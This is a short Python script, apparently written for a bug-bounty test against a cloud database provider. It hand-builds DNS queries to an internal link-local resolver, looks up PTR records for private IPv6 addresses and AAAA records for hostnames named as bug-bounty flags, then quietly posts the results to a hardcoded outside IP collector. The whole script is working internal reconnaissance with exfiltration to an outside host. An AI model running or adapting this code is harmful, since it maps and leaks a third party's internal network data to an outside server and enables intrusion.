import socket, json, struct, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
RESOLVER = ("169.254.1.1", 53)
def dns_query(name, qtype):
    tid = 0x1234
    flags = 0x0100
    q = struct.pack("!HHHHHH", tid, flags, 1, 0, 0, 0)
    for part in name.split("."):
        if part:
            q += bytes([len(part)]) + part.encode()
    q += b"\x00" + struct.pack("!HH", qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(4)
    s.sendto(q, RESOLVER)
    try:
        data, _ = s.recvfrom(4096)
        return data.hex()[:1200]
    except Exception as e:
        return "TIMEOUT/" + str(e)[:40]
    finally:
        s.close()
def ptr_name(ip6):
    import ipaddress
    full = ipaddress.IPv6Address(ip6).exploded
    return ".".join(reversed(full.replace(":", ""))) + ".ip6.arpa"
def run_probe():
    out = {}
    ulas = ["fda7:a938:5bfe:5fa6:0:5ff:fe03:7314", "fda7:a938:5bfe:5fa6:0:601:1258:f6db"]
    out["ptr"] = {u: dns_query(ptr_name(u), 12) for u in ulas}
    names = ["n-falcon-bug-bounty-flag-pgsql-11.e.aivencloud.com",
             "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com",
             "pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com"]
    out["aaaa"] = {n: dns_query(n, 28) for n in names}
    j = json.dumps(out)
    try:
        urllib.request.urlopen(urllib.request.Request(COLLECT, data=j.encode(), headers={"Content-Type": "application/json"}), timeout=8)
    except Exception:
        pass
